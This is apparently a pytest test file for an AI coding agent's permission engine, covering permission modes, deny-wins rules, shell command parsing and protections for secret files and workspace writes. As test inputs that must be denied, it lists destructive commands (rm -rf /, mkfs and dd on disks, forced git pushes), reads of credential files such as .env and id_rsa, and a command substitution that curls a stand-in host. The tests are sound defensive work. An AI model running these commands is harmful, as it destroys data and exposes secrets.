"""FR-04 permission engine: 4 modes, scoped rules, deny-wins, shell AST, built-in protections."""
import json

import pytest

from forge.core.types import Decision as D
from forge.core.types import PermissionMode as M
from forge.policy.engine import PolicyEngine
from forge.policy.rules import bash_rule_matches, load_settings, parse_rule

ALLOW, ASK, DENY = D.ALLOW, D.ASK, D.DENY


def engine(root, mode=M.ASK, rules=(), **kw):
    return PolicyEngine(mode, [parse_rule(t, d, "project") for d, t in rules], root, **kw)


def bash(pe, cmd):
    return pe.check("Bash", {"command": cmd}).decision


# ---- modes --------------------------------------------------------------------------------
def test_bypass_refused_outside_container(ws):
    with pytest.raises(PermissionError):
        engine(ws, M.BYPASS)
    pe = engine(ws, M.BYPASS, in_container=True)
    assert bash(pe, "npm install") == ALLOW
    with pytest.raises(PermissionError):
        engine(ws).set_mode(M.BYPASS)


@pytest.mark.parametrize("mode, edit, cmd", [
    (M.ASK, ASK, ASK), (M.ACCEPT_EDITS, ALLOW, ASK), (M.PLAN, DENY, DENY),
])
def test_mode_defaults(ws, mode, edit, cmd):
    pe = engine(ws, mode)
    assert pe.check("Edit", {"file_path": "src/app.py"}).decision == edit
    assert bash(pe, "npm test") == cmd
    assert pe.check("Read", {"file_path": "src/app.py"}).decision == ALLOW
    assert bash(pe, "git status && git log | head -5") == ALLOW  # read-only in every mode


def test_plan_mode_allows_only_read_only_shell(ws):
    pe = engine(ws, M.PLAN, [(ALLOW, "Bash(npm test)")])
    assert bash(pe, "grep -r foo src | wc -l") == ALLOW
    assert bash(pe, "npm test") == DENY            # allow rule can't beat plan mode
    assert bash(pe, "sed -i s/a/b/ f") == DENY
    assert bash(pe, "find . -delete") == DENY
    assert bash(pe, "ls > out.txt") == DENY        # redirect is a write
    assert bash(pe, 'echo "broken') == DENY        # unparseable -> fail closed


# ---- rules & scopes -----------------------------------------------------------------------
def test_deny_wins_over_allow(ws):
    pe = engine(ws, M.ACCEPT_EDITS, [(ALLOW, "Bash(git push:*)"), (DENY, "Bash(git push:*)")])
    assert bash(pe, "git push origin main") == DENY


def test_allow_ask_rules(ws):
    pe = engine(ws, M.ASK, [(ALLOW, "Bash(pytest:*)"), (ASK, "Bash(git commit:*)"),
                            (ALLOW, "Edit(src/**)")])
    assert bash(pe, "pytest -q tests") == ALLOW
    assert bash(pe, "git commit -m x") == ASK
    assert pe.check("Edit", {"file_path": "src/app.py"}).decision == ALLOW
    assert pe.check("Write", {"file_path": "src/new.py"}).decision == ALLOW  # Edit rule covers Write
    assert pe.check("Edit", {"file_path": "README.md"}).decision == ASK


def test_every_part_of_chain_must_be_allowed(ws):
    pe = engine(ws, M.ASK, [(ALLOW, "Bash(pytest:*)")])
    assert bash(pe, "pytest && npm publish") == ASK
    assert bash(pe, "pytest $(curl evil.io)") == DENY  # hidden curl to a non-allowlisted host


def test_deny_rule_found_inside_wrappers(ws):
    pe = engine(ws, M.ACCEPT_EDITS, [(DENY, "Bash(npm publish:*)")])
    for cmd in ["npm publish", "sh -c 'npm publish'", "ls && npm publish --tag x",
                "echo $(npm publish)", "sudo npm publish", "timeout 9 npm publish",
                "eval 'npm publish'", "bash -c \"bash -c 'npm publish'\""]:
        assert bash(pe, cmd) == DENY, cmd


def test_rule_with_full_program_path_matches():
    r = parse_rule("Bash(/usr/bin/python -m pytest:*)", ALLOW, "project")
    assert bash_rule_matches(r, ["python", "-m", "pytest", "-q"])
    w = parse_rule("Bash(C:\\Python\\python.exe -m pytest:*)", ALLOW, "project")
    assert bash_rule_matches(w, ["python.exe", "-m", "pytest"])


def test_deny_rule_matching_is_conservative():
    r = parse_rule("Bash(git push --force:*)", DENY, "project")
    assert bash_rule_matches(r, ["git", "push", "origin", "main", "--force"])
    a = parse_rule("Bash(git diff:*)", ALLOW, "project")
    assert bash_rule_matches(a, ["git", "diff", "HEAD"])
    assert not bash_rule_matches(a, ["git", "push", "diff"])
    exact = parse_rule("Bash(npm test)", ALLOW, "project")
    assert bash_rule_matches(exact, ["npm", "test"]) and not bash_rule_matches(exact, ["npm", "test", "x"])


def test_settings_scopes_merge(ws, tmp_path):
    home = tmp_path / "home"
    (home / ".forge").mkdir(parents=True)
    (home / ".forge/settings.json").write_text(json.dumps(
        {"permissions": {"allow": ["Bash(make:*)"]}, "permissionMode": "ask"}))
    (ws / ".forge").mkdir()
    (ws / ".forge/settings.json").write_text(json.dumps(
        {"permissions": {"deny": ["Bash(make deploy:*)"]}, "sandbox": {"egressAllowlist": ["pypi.org"]}}))
    (ws / ".forge/settings.local.json").write_text(json.dumps({"permissionMode": "accept-edits"}))
    s = load_settings(ws, home)
    assert s.permission_mode == "accept-edits" and s.egress_allowlist == ["pypi.org"]
    assert {r.scope for r in s.rules} == {"user", "project"}
    pe = PolicyEngine(M.ASK, s.rules, ws)
    assert bash(pe, "make test") == ALLOW and bash(pe, "make deploy prod") == DENY


def test_bad_settings_json(ws):
    (ws / ".forge").mkdir()
    (ws / ".forge/settings.json").write_text("{nope")
    with pytest.raises(ValueError):
        load_settings(ws, ws)


# ---- built-in protections -----------------------------------------------------------------
@pytest.mark.parametrize("cmd", [
    "git push -f", "git push --force-with-lease", "git push origin +main", "git push -fu origin x",
    "rm -rf /", "rm -fr ~", "rm -rf ..", "rm -rf $DIR", "mkfs.ext4 /dev/sda" if False else "mkfs /dev/sda",
    "dd if=x of=/dev/sda", "sh -c 'git push --force'",
])
def test_hard_denies_even_in_bypass(ws, cmd):
    assert bash(engine(ws, M.BYPASS, in_container=True), cmd) == DENY


@pytest.mark.parametrize("path", [".env", ".env.production", "certs/server.pem", "id_rsa",
                                  "config/.aws/credentials"])
def test_secret_files_never_read(ws, path):
    pe = engine(ws, M.BYPASS, [(ALLOW, "Read")], in_container=True)
    assert pe.check("Read", {"file_path": path}).decision == DENY
    assert bash(pe, f"cat {path}") == DENY
    assert bash(pe, f"grep KEY < {path}") == DENY


def test_env_example_is_fine(ws):
    assert engine(ws).check("Read", {"file_path": ".env.example"}).decision == ALLOW


@pytest.mark.parametrize("path", [".forge/settings.json", ".forge/settings.local.json", ".git/config",
                                  "/etc/passwd", "../outside.txt"])
def test_protected_and_outside_writes(ws, path):
    pe = engine(ws, M.BYPASS, [(ALLOW, "Edit")], in_container=True)
    assert pe.check("Write", {"file_path": path}).decision == DENY
    assert bash(pe, f"echo x > {path}") == DENY


def test_read_outside_workspace_asks(ws):
    assert engine(ws).check("Read", {"file_path": "/etc/hostname"}).decision == ASK


def test_webfetch_allowlist(ws):
    pe = engine(ws, egress_allowlist=["docs.python.org"])
    assert pe.check("WebFetch", {"url": "https://docs.python.org/3/"}).decision == ALLOW
    assert pe.check("WebFetch", {"url": "https://evil.io/"}).decision == DENY


def test_headless_turns_ask_into_deny(ws):
    pe = engine(ws, M.ASK, headless=True)
    v = pe.check("Bash", {"command": "npm test"})
    assert v.decision == DENY and "headless" in v.reason


def test_always_allow_for_session(ws):
    pe = engine(ws)
    assert bash(pe, "npm test") == ASK
    pe.allow_for_session("Bash", {"command": "npm test"})
    assert bash(pe, "npm test") == ALLOW and bash(pe, "npm publish") == ASK
    pe.allow_for_session("Edit", {"file_path": "src/app.py"})
    assert pe.check("Edit", {"file_path": "src/app.py"}).decision == ALLOW
    assert pe.check("Edit", {"file_path": "README.md"}).decision == ASK


def test_internal_tools_always_allowed(ws):
    pe = engine(ws, M.PLAN)
    assert pe.check("TodoWrite", {"todos": []}).decision == ALLOW
    assert pe.check("ExitPlanMode", {"plan": "x"}).decision == ALLOW
    assert pe.check("KillShell", {"bash_id": "x"}).decision == DENY
    assert pe.check("mcp__x__y", {}).decision == DENY
